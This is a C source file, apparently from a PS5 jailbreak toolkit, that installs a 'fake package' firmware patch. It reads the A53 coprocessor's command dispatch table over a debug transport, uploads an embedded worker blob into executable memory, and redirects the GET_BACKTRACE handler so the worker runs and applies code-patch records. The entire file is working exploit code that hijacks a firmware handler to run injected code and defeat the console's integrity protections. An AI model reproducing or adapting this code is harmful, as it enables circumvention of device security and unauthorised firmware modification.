#include "fpkg_msgbuf_backend.h"
#include "fpkg_msgbuf_layout.h"
#include "fpkg_msgbuf_profile.h"
#include "a53_transport.h"
#include "fpkg_bootstrap_common.h"
#include <ps5/klog.h>

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include "utils.h"

extern uint64_t sceKernelReadTsc(void);
extern const uint8_t fpkg_msgbuf_blob_common_start[];
extern const uint8_t fpkg_msgbuf_blob_common_end[];

_Static_assert(FPKG_BOOTSTRAP_RECORD_COUNT == FPKG_MSGBUF_RECORD_COUNT,
               "MSGBUF worker record count");
_Static_assert(sizeof(struct fpkg_bootstrap_record) == 16,
               "MSGBUF record ABI");

_Static_assert(MSGBUF_NEW_TABLE_PUBLISH_SIZE == 0x18U &&
               MSGBUF_NEW_TABLE_SNAPSHOT_PREFIX >=
                   MSGBUF_DECI_PREFIX_SIZE + 0x20U &&
               MSGBUF_NEW_TABLE_SNAPSHOT_PREFIX + 0x18U + 0x117U <
                   MSGBUF_NEW_TABLE_SNAPSHOT_SIZE &&
               MSGBUF_NEW_TABLE_PUBLISH_OFF_1200 -
                   MSGBUF_NEW_TABLE_SNAPSHOT_PREFIX +
                   MSGBUF_NEW_TABLE_SNAPSHOT_SIZE <=
                   MSGBUF_NEW_TABLE_READ_LANDING_OFF &&
               MSGBUF_NEW_TABLE_READ_LANDING_OFF < 0x2000U,
               "11.60+ table publication suffix bounds");
_Static_assert(MSGBUF_NEW_WORKER_VA_1160 + MSGBUF_NEW_MAX_LANDING_SPAN <=
                   0x123000U &&
               MSGBUF_NEW_WORKER_VA_1200 + MSGBUF_NEW_MAX_LANDING_SPAN <=
                   0x124000U,
               "11.60+ GET_MSGBUF worker must fit dev text page tail");
_Static_assert(MSGBUF_NEW_WORKER_VA_1160 - MSGBUF_DECI_PREFIX_SIZE >=
                   0x1225a0U &&
               MSGBUF_NEW_WORKER_VA_1200 - MSGBUF_DECI_PREFIX_SIZE >=
                   0x1235a0U,
               "GET_MSGBUF response must start after the dev text image");
_Static_assert(MSGBUF_NEW_WORKER_VA_12_13_DEVKIT -
                   MSGBUF_DECI_PREFIX_SIZE >= 0x12459dU + 0x80U &&
               MSGBUF_NEW_WORKER_VA_12_13_DEVKIT +
                   MSGBUF_WORKER_UPLOAD_SIZE + 0x8cU <= 0x125000U,
               "12.x/13.x devkit worker and DMA spill must fit mapped text tail");
_Static_assert(MSGBUF_WORKER_UPLOAD_SIZE <= MSGBUF_NEW_MAX_LANDING_SPAN &&
               MSGBUF_NEW_WORKER_VA_1160 +
                   MSGBUF_WORKER_UPLOAD_SIZE <= 0x123000U &&
               MSGBUF_NEW_WORKER_VA_1200 +
                   MSGBUF_WORKER_UPLOAD_SIZE <= 0x124000U,
               "GET_MSGBUF worker and table publication bounds");

static int read_dispatch_window(const struct fpkg_msgbuf_address_profile *profile,
                                uint64_t publish_pa,
                                uint8_t *window) {
    const uint32_t size = MSGBUF_NEW_TABLE_SNAPSHOT_SIZE;
    const int rc = a53_transport_msgbuf_read_window(
        profile->firmware, publish_pa - MSGBUF_NEW_TABLE_SNAPSHOT_PREFIX,
        window, size);
    if (rc != 0) {
        klog_printf("kstuff-ng: fpkg: [!] GET_BACKTRACE table window read failed: rc=%d size=0x%x\n",
               rc, size);
        return -1;
    }
    const size_t entry_off = MSGBUF_NEW_TABLE_SNAPSHOT_PREFIX - 8U;
    uint64_t command_type, command_size, stock_handler;
    memcpy(&command_type, window + entry_off + 8, 8);
    memcpy(&command_size, window + entry_off + 0x10, 8);
    memcpy(&stock_handler, window + entry_off + 0x18, 8);
    if (command_type != 0x01050030U || command_size != 0x28U ||
        stock_handler != profile->handler_va) {
        klog_printf("kstuff-ng: fpkg: [!] GET_BACKTRACE table entry mismatch: type=0x%llx "
               "size=0x%llx handler=0x%llx\n",
               (unsigned long long)command_type,
               (unsigned long long)command_size,
               (unsigned long long)stock_handler);
        return -1;
    }
    const uint32_t types[2] = {0x01040021U, 0x01190201U};
    const uint64_t handlers[2] = {profile->read_memory_handler_va,
                                  profile->msgbuf_handler_va};
    const size_t offsets[2] = {entry_off - 0x40U,
                               entry_off + 0x20U};
    for (unsigned i = 0; i < 2; ++i) {
        memcpy(&command_type, window + offsets[i] + 8, 8);
        memcpy(&command_size, window + offsets[i] + 0x10, 8);
        memcpy(&stock_handler, window + offsets[i] + 0x18, 8);
        if (command_type != types[i] || command_size != 0x28U ||
            stock_handler != handlers[i]) {
            klog_printf("kstuff-ng: fpkg: [!] A53 dispatch entry %u mismatch: type=0x%llx "
                   "size=0x%llx handler=0x%llx\n", i,
                   (unsigned long long)command_type,
                   (unsigned long long)command_size,
                   (unsigned long long)stock_handler);
            return -1;
        }
    }
    uint32_t terminator;
    memcpy(&terminator, window + entry_off + 0x68U, sizeof(terminator));
    if (terminator != 0x01ffffffU) {
        klog_printf("kstuff-ng: fpkg: [!] A53 dispatch terminator mismatch: 0x%08x\n", terminator);
        return -1;
    }
    return 0;
}

static int msgbuf_install(void *context,
                           const struct fpkg_bootstrap_record *records,
                           uint32_t count) {
    const struct fpkg_msgbuf_address_profile *profile = context;
    if (!profile || !records ||
        count != FPKG_BOOTSTRAP_RECORD_COUNT)
        return -1;
    const size_t blob_size = (uintptr_t)fpkg_msgbuf_blob_common_end -
                            (uintptr_t)fpkg_msgbuf_blob_common_start;
    const uint64_t worker_pa = profile->worker_va + 0x87f00000ULL;
    const uint64_t dispatch_pa = profile->dispatch_entry_va + 0x87f00018ULL;
    const uint64_t publish_pa = dispatch_pa - 0x10U;
    const uint32_t upload_size = MSGBUF_WORKER_UPLOAD_SIZE;
    const uint32_t request_bytes = sizeof(struct fpkg_bootstrap_deci_plan) +
        MSGBUF_NEW_TABLE_SNAPSHOT_SIZE;
    uint8_t *blob = NULL;
    uint8_t *deci_payload = NULL;
    int result = FPKG_PATCH_FAILURE;
    if (!fpkg_bootstrap_profile_valid(
            profile->worker_va, worker_pa, profile->handler_va,
            dispatch_pa, upload_size, 1) ||
        blob_size != upload_size)
        return -1;
    const struct fpkg_bootstrap_address_range ranges[] = {
        {0x04e00000ULL, 0x04f00000ULL},
        {0x06400000ULL, 0x06500000ULL},
    };
    uint32_t invalid_index;
    if (!fpkg_bootstrap_validate_records(records, count, ranges,
            sizeof(ranges) / sizeof(ranges[0]), &invalid_index)) {
        klog_printf("kstuff-ng: fpkg: [!] MSGBUF record %u has an unexpected IO-regime VA 0x%lx\n",
               invalid_index,
               (unsigned long)records[invalid_index].address);
        return -1;
    }
    /* The transport's initial IODUMP is complete. Wait once before the
     * first GET_MSGBUF table snapshot. */
    if (a53_transport_msgbuf_wait_quiet() != 0) {
        klog_printf("kstuff-ng: fpkg: [!] MDSR did not stabilize before GET_MSGBUF\n");
        return FPKG_PATCH_FAILURE;
    }
    deci_payload = malloc(request_bytes);
    if (!deci_payload ||
        read_dispatch_window(profile, publish_pa,
            deci_payload + sizeof(struct fpkg_bootstrap_deci_plan)) != 0)
        goto out;
    blob = malloc(upload_size);
    if (!blob)
        goto out;
    const uint64_t nonce = sceKernelReadTsc() ^
        ((uint64_t)profile->firmware << 24) ^ profile->stub_pa;
    fpkg_bootstrap_stage_deci_plan(
        (struct fpkg_bootstrap_deci_plan *)deci_payload, nonce, records);
    memcpy(blob, fpkg_msgbuf_blob_common_start, blob_size);
    const struct fpkg_bootstrap_worker_config worker_config = {
        .request_bytes = request_bytes,
        .response_va = profile->response_va,
        .restore_words = MSGBUF_NEW_TABLE_SNAPSHOT_SIZE / 8,
        .restore_va = publish_pa - 0x87f00000ULL -
                      MSGBUF_NEW_TABLE_SNAPSHOT_PREFIX,
    };
    memcpy(blob + FPKG_BOOTSTRAP_WORKER_CONFIG_OFF,
           &worker_config, sizeof(worker_config));

    /* Preserve the original table in the DECI plan; publish only a
     * stack copy of the three changed dispatch fields. */
    uint8_t hook_source[MSGBUF_NEW_TABLE_PUBLISH_SIZE];
    memcpy(hook_source, deci_payload + sizeof(struct fpkg_bootstrap_deci_plan) +
           MSGBUF_NEW_TABLE_SNAPSHOT_PREFIX, sizeof(hook_source));
    memcpy(hook_source + 0x10U, &profile->worker_va,
           sizeof(profile->worker_va));

    /* A second full publication is safe only when both completed
     * GET_BACKTRACE requests demonstrably ran the stock handler. */
    const unsigned max_cycles = FPKG_BOOTSTRAP_MAX_CYCLES;
    result = FPKG_PATCH_REBOOT_REQUIRED;
    for (unsigned cycle = 1; cycle <= max_cycles; ++cycle) {
        if (cycle > 1) {
            sleep(FPKG_BOOTSTRAP_RETRY_DELAY_SECONDS);
            if (a53_transport_msgbuf_wait_quiet() != 0) {
                klog_printf("kstuff-ng: fpkg: [!] MDSR did not stabilize before GET_BACKTRACE retry cycle %u\n",
                            cycle);
                goto out;
            }
        }
        /* GET_MSGBUF targets the verified executable tail. Re-upload the
         * worker and republish the hook on each confirmed-stock retry. */
        const int sent = a53_transport_msgbuf_far_write(
            profile->firmware, worker_pa, blob,
            upload_size, upload_size);
        if (sent != 0) {
            if (sent == -2) {
                klog_printf("kstuff-ng: fpkg: [!] GET_MSGBUF upload preflight rejected the landing\n");
                result = cycle == 1 ? FPKG_PATCH_FAILURE :
                                      FPKG_PATCH_REBOOT_REQUIRED;
                goto out;
            }
            klog_printf("kstuff-ng: fpkg: [!] GET_MSGBUF worker upload failed; reboot before another attempt\n");
            goto out;
        }
        klog_printf("kstuff-ng: fpkg: Writing GET_BACKTRACE handler: "
                    "table 0x%x B, pointer 8 B, worker VA 0x%llx\n",
                    MSGBUF_NEW_TABLE_PUBLISH_SIZE,
                    (unsigned long long)profile->worker_va);
        if (a53_transport_msgbuf_publish_data(profile->firmware,
                publish_pa, hook_source, sizeof(hook_source)) != 0) {
            klog_printf("kstuff-ng: fpkg: [!] GET_BACKTRACE table write failed; reboot before retry\n");
            goto out;
        }
        /* Issue both lane requests before the first worker call.
         * Neither parsed result gates the install. */
        klog_printf("kstuff-ng: fpkg: Pre-worker READ_MEMORY: probing lane0 and lane1\n");
        const int lane0_read =
            a53_transport_msgbuf_core0_cache_sync_quiet(profile->firmware);
        const int lane1_read =
            a53_transport_msgbuf_core1_cache_sync_quiet(profile->firmware);
        klog_printf("kstuff-ng: fpkg: Pre-worker READ_MEMORY (ignored): lane0=%d lane1=%d\n",
               lane0_read, lane1_read);
        struct fpkg_bootstrap_worker_result reply;
        enum a53_core_lane executed_lane = A53_CORE_LANE1;
        const int invoked = a53_transport_msgbuf_invoke_backtrace(
            profile->firmware, deci_payload, request_bytes, nonce, &reply,
            &executed_lane);
        if (invoked == 1) {
            if (cycle < max_cycles) {
                klog_printf("kstuff-ng: fpkg: GET_BACKTRACE stock on both lanes; retrying worker and hook in 2 s (cycle %u/%u)\n",
                            cycle + 1, max_cycles);
                continue;
            }
            klog_printf("kstuff-ng: fpkg: [!] GET_BACKTRACE stock on both lanes after %u cycle(s); reboot required\n",
                        cycle);
            goto out;
        }
        if (invoked != 0)
            goto out;
        const struct fpkg_bootstrap_result outcome =
            fpkg_bootstrap_result_from_worker(&reply);
        const int completed = outcome.restored;
        if (!fpkg_bootstrap_result_valid(&outcome, count,
                FPKG_BOOTSTRAP_MSGBUF_TABLE)) {
            const char *fault = reply.status == 2 ? "invalid record VA" :
                                reply.status == 7 ? "stage-1 VA translation" :
                                reply.status == 10 ? "stage-3 write translation" :
                                                     NULL;
            klog_printf("kstuff-ng: fpkg: Worker check failed: status %u, "
                        "verified %u/%u, hook complete %d\n",
                        reply.status, reply.verified, count, completed);
            notify("Worker check failed: status %u, "
                   "verified %u/%u, hook complete %d",
                   reply.status, reply.verified, count, completed);
            klog_printf("kstuff-ng: fpkg: [!] MSGBUF stopped: status=%u record=%u verified=%u completed=%d\n",
                        reply.status, reply.index, reply.verified, completed);
            if (fault)
                klog_printf("kstuff-ng: fpkg: [!] MSGBUF worker fault: %s\n", fault);
            if (reply.index < count) {
                const struct fpkg_bootstrap_record *record = &records[reply.index];
                klog_printf("kstuff-ng: fpkg: [!] MSGBUF record VA=0x%lx stock=0x%08x replacement=0x%08x\n",
                            (unsigned long)record->address, record->expected,
                            record->replacement);
            }
            goto out;
        }
        const unsigned attempt = (cycle - 1U) * 2U +
            (executed_lane == A53_CORE_LANE1 ? 1U : 2U);
        if (attempt > 1U)
            klog_printf("kstuff-ng: fpkg: Worker check passed: %u/%u records, table restored; GET_BACKTRACE attempt %u (cycle %u/%u, lane%d)\n",
                        reply.verified, count,
                        attempt, cycle, max_cycles, executed_lane);
        else
            klog_printf("kstuff-ng: fpkg: Worker check passed: %u/%u records, table restored\n",
                        reply.verified, count);
        result = FPKG_PATCH_SUCCESS;
        break;
    }
out:
    free(deci_payload);
    free(blob);
    return result;
}

int fpkg_msgbuf_enable(struct fpkg_patch_transport *transport,
                       uint32_t firmware, enum fpkg_target_type target) {
    if (!transport ||
        (target != FPKG_TARGET_RETAIL && target != FPKG_TARGET_TESTKIT &&
         target != FPKG_TARGET_DEVKIT))
        return -1;
    const struct fpkg_msgbuf_address_profile *profile =
        fpkg_msgbuf_address_profile_for(firmware, target);
    if (!profile)
        return -1;
    transport->context = (void *)profile;
    transport->install_bootstrap = msgbuf_install;
    transport->bootstrap_write_backend = 0;
    return 0;
}
